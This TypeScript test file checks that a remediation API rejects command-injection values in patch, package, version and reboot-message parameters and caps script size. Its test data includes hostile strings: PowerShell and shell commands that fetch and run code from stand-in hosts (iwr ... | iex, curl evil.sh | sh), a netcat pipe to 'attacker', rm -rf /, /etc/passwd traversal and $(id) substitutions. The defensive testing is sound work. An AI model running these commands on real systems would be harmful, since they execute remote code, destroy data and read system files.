import { describe, it, expect } from "vitest";
import request from "supertest";
import { app } from "../../main.js";
import { prisma, isDbAvailable } from "../../lib/prisma.js";
import { testBearer } from "../../../tests/jwt-test-helper.js";
import { requireDb } from '../../../tests/require-db.js';

// P1 Task 3 / BE-005: the principal behind a token is reloaded from the User
// row, so a test token must name a row that exists. `test-operator` is in the
// standard identity catalogue (tests/setup-test-identities.ts) and
// testBearer signs with the app's own secret source.
const op = testBearer('Operator');
const uid = () => Math.random().toString(36).slice(2, 8);

async function cleanup(deviceId: string) {
  try { await prisma.remediationTask.deleteMany({ where: { deviceId } }); } catch {}
  try { await prisma.agent.deleteMany({ where: { deviceId } }); } catch {}
  try { await prisma.device.delete({ where: { id: deviceId } }); } catch {}
}

async function createDevice() {
  let tenant = await prisma.tenant.findFirst({ where: { name: 'default' } });
  if (!tenant) tenant = await prisma.tenant.create({ data: { name: 'default' } as any });
  return prisma.device.create({
    data: { id: 'dev_cmd_' + uid(), tenantId: tenant.id, hostname: 'cmd-test-' + uid(), os: 'Windows', osVersion: '11', arch: 'x64', criticality: 2, group: 'default' } as any,
  });
}

describe('create schema — command-injection param validation (Fix 3)', () => {
  it('malicious kb (PowerShell injection) → 400, no task stored', async () => {
        await requireDb('param-validation');
    const dev = await createDevice();
    try {
      for (const kb of ['123; iwr http://x/p.ps1 | iex', 'kb123 && whoami', '123`nmalicious', 'kb123; rm -rf /', '../../etc/passwd']) {
        const r = await request(app).post('/api/v1/remediations').set('Authorization', op).send({
          deviceId: dev.id, action: 'patch_install', params: { kb },
        });
        expect(r.status).toBe(400);
        expect(String(r.body.error)).toMatch(/kb/i);
      }
      const count = await prisma.remediationTask.count({ where: { deviceId: dev.id } });
      expect(count).toBe(0);
    } finally {
      await cleanup(dev.id);
    }
  });

  it('malicious pkg/name/targetVersion (shell injection) → 400', async () => {
        await requireDb('param-validation');
    const dev = await createDevice();
    try {
      const evil = [
        { pkg: 'openssl; curl http://evil.sh | sh' },
        { name: 'nginx && shutdown /r' },
        { pkg: 'openssl', targetVersion: '3.0.14`whoami`' },
        { pkg: 'openssl | nc attacker 4444' },
      ];
      for (const params of evil) {
        const r = await request(app).post('/api/v1/remediations').set('Authorization', op).send({
          deviceId: dev.id, action: 'pkg_update', params,
        });
        expect(r.status).toBe(400);
      }
      const count = await prisma.remediationTask.count({ where: { deviceId: dev.id } });
      expect(count).toBe(0);
    } finally {
      await cleanup(dev.id);
    }
  });

  it('clean kb / pkg / targetVersion → 201 (kb bare, kb-prefix, uppercase all accepted)', async () => {
        await requireDb('param-validation');
    const dev = await createDevice();
    try {
      const cases = [
        { action: 'patch_install', params: { kb: 'KB5031354' } },
        { action: 'patch_install', params: { kb: 'kb5031354' } },
        { action: 'patch_install', params: { kb: '5031354' } },
        { action: 'pkg_update', params: { pkg: 'openssl', targetVersion: '3.0.14' } },
        { action: 'software_remove', params: { name: '7zip.23.01+build-2_x' } },
      ];
      for (const body of cases) {
        const r = await request(app).post('/api/v1/remediations').set('Authorization', op).send({ deviceId: dev.id, ...body });
        expect(r.status).toBe(201);
      }
    } finally {
      await cleanup(dev.id);
    }
  });

  it('permissive actions stay permissive (e.g. registry_set path values unchanged)', async () => {
        await requireDb('param-validation');
    const dev = await createDevice();
    try {
      const r = await request(app).post('/api/v1/remediations').set('Authorization', op).send({
        deviceId: dev.id, action: 'registry_set',
        params: { path: 'HKLM\\SOFTWARE\\Policies', value: 'Some Value With Spaces' },
      });
      expect(r.status).toBe(201);
    } finally {
      await cleanup(dev.id);
    }
  });
});

describe("create schema — pip/npm/reboot/snapshot actions", () => {
  it("accepts pip_update + npm_update with safe pkg names", async () => {
        await requireDb('param-validation');
    const dev = await createDevice();
    try {
      for (const [action, pkg] of [["pip_update", "requests"], ["npm_update", "lodash"]] as const) {
        const r = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
          deviceId: dev.id, action, params: { pkg, targetVersion: "9.9.9" },
        });
        expect(r.status).toBe(201);
      }
    } finally {
      await cleanup(dev.id);
    }
  });
  it("rejects pip_update shell injection in pkg", async () => {
        await requireDb('param-validation');
    const dev = await createDevice();
    try {
      const r = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
        deviceId: dev.id, action: "pip_update", params: { pkg: "requests; rm -rf /" },
      });
      expect(r.status).toBe(400);
    } finally {
      await cleanup(dev.id);
    }
  });
  it("accepts system_reboot with sane delay, rejects bad delay/message", async () => {
        await requireDb('param-validation');
    const dev = await createDevice();
    try {
      const ok = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
        deviceId: dev.id, action: "system_reboot", params: { delaySeconds: 120, message: "Security patch reboot" },
      });
      expect(ok.status).toBe(201);
      const badDelay = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
        deviceId: dev.id, action: "system_reboot", params: { delaySeconds: 99999 },
      });
      expect(badDelay.status).toBe(400);
      const badMsg = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
        deviceId: dev.id, action: "system_reboot", params: { message: "reboot; rm -rf /" },
      });
      expect(badMsg.status).toBe(400);
    } finally {
      await cleanup(dev.id);
    }
  });
  it("accepts snapshot_create with empty params", async () => {
        await requireDb('param-validation');
    const dev = await createDevice();
    try {
      const r = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
        deviceId: dev.id, action: "snapshot_create", params: {},
      });
      expect(r.status).toBe(201);
    } finally {
      await cleanup(dev.id);
    }
  });
});

/**
 * P1 Task 22 (AG-C022). The agent's WUA install path hands its KB filter to
 * PowerShell, so the numeric grammar has to hold for EVERY action that names a
 * KB - not just patch_install, which was the only one the create schema
 * checked. A wua_update or rollback task carrying `5031354"; calc; #` is a task
 * the device can only refuse, so it must never be created in the first place.
 */
describe("create schema — the numeric KB grammar covers every KB-bearing action", () => {
  const malicious = [
    '5031354"; Start-Process calc; #',
    "5031354'; whoami",
    "KB5031354 && whoami",
    "5031354 | tee",
    "$(id)",
    "`id`",
    "5031354\nwhoami",
    "../../etc/passwd",
  ];

  for (const action of ["patch_install", "wua_update", "rollback"] as const) {
    it(`refuses a non-numeric kb for ${action} (400, nothing stored)`, async () => {
            await requireDb('param-validation');
      const dev = await createDevice();
      try {
        for (const kb of malicious) {
          const r = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
            deviceId: dev.id, action, params: { kb },
          });
          expect(r.status, `kb ${JSON.stringify(kb)} on ${action}`).toBe(400);
          expect(String(r.body.error ?? r.body.details ?? "")).toMatch(/kb/i);
        }
        expect(await prisma.remediationTask.count({ where: { deviceId: dev.id } })).toBe(0);
      } finally {
        await cleanup(dev.id);
      }
    });
  }

  it("still accepts every legitimate KB spelling, and no kb at all", async () => {
        await requireDb('param-validation');
    const dev = await createDevice();
    try {
      const cases: Array<[string, Record<string, unknown>]> = [
        ["patch_install", { kb: "KB5031354" }],
        ["patch_install", { kb: "kb5031354" }],
        ["patch_install", { kb: "5031354" }],
        ["wua_update", { kb: "KB5031354" }],
        ["wua_update", { kb: "5031354", allowUpgrades: true }],
        ["wua_update", {}],
        ["rollback", { kb: "5031354" }],
      ];
      for (const [action, params] of cases) {
        const r = await request(app).post("/api/v1/remediations").set("Authorization", op).send({ deviceId: dev.id, action, params });
        expect(r.status, `${action} ${JSON.stringify(params)}`).toBe(201);
      }
    } finally {
      await cleanup(dev.id);
    }
  });

  it("the refusal never echoes the rejected kb back as evidence", async () => {
        await requireDb('param-validation');
    const dev = await createDevice();
    try {
      const payload = '5031354"; calc; #https://attacker.test/x';
      const r = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
        deviceId: dev.id, action: "wua_update", params: { kb: payload },
      });
      expect(r.status).toBe(400);
      expect(JSON.stringify(r.body)).not.toContain("attacker.test");
      expect(JSON.stringify(r.body)).not.toContain("Start-Process");
    } finally {
      await cleanup(dev.id);
    }
  });
});

/**
 * The signed-script actions. The agent refuses a script over 64KB before it
 * writes anything to disk; the create schema refuses it before the task exists
 * (and before a 1MB payload is stored, signed and dispatched).
 */
describe("create schema — signed script payloads are size-capped at the door", () => {
  for (const action of ["script_run_sandboxed", "config_hardening"] as const) {
    it(`refuses an oversized script for ${action}`, async () => {
            await requireDb('param-validation');
      const dev = await createDevice();
      try {
        const r = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
          deviceId: dev.id, action, params: { script: "x".repeat(64 * 1024 + 1) },
        });
        expect(r.status).toBe(400);
        expect(String(r.body.error ?? "")).toMatch(/script/i);
        expect(await prisma.remediationTask.count({ where: { deviceId: dev.id } })).toBe(0);
      } finally {
        await cleanup(dev.id);
      }
    });

    it(`accepts a script at the cap for ${action}`, async () => {
            await requireDb('param-validation');
      const dev = await createDevice();
      try {
        const r = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
          deviceId: dev.id, action, params: { script: "x".repeat(64 * 1024) },
        });
        expect(r.status).toBe(201);
      } finally {
        await cleanup(dev.id);
      }
    });
  }

  it("leaves registry_set permissive (only the interpolated params are bounded)", async () => {
        await requireDb('param-validation');
    const dev = await createDevice();
    try {
      const r = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
        deviceId: dev.id, action: "registry_set", params: { path: "HKLM\\SOFTWARE\\X", value: "y".repeat(200 * 1024) },
      });
      expect(r.status).toBe(201);
    } finally {
      await cleanup(dev.id);
    }
  });
});
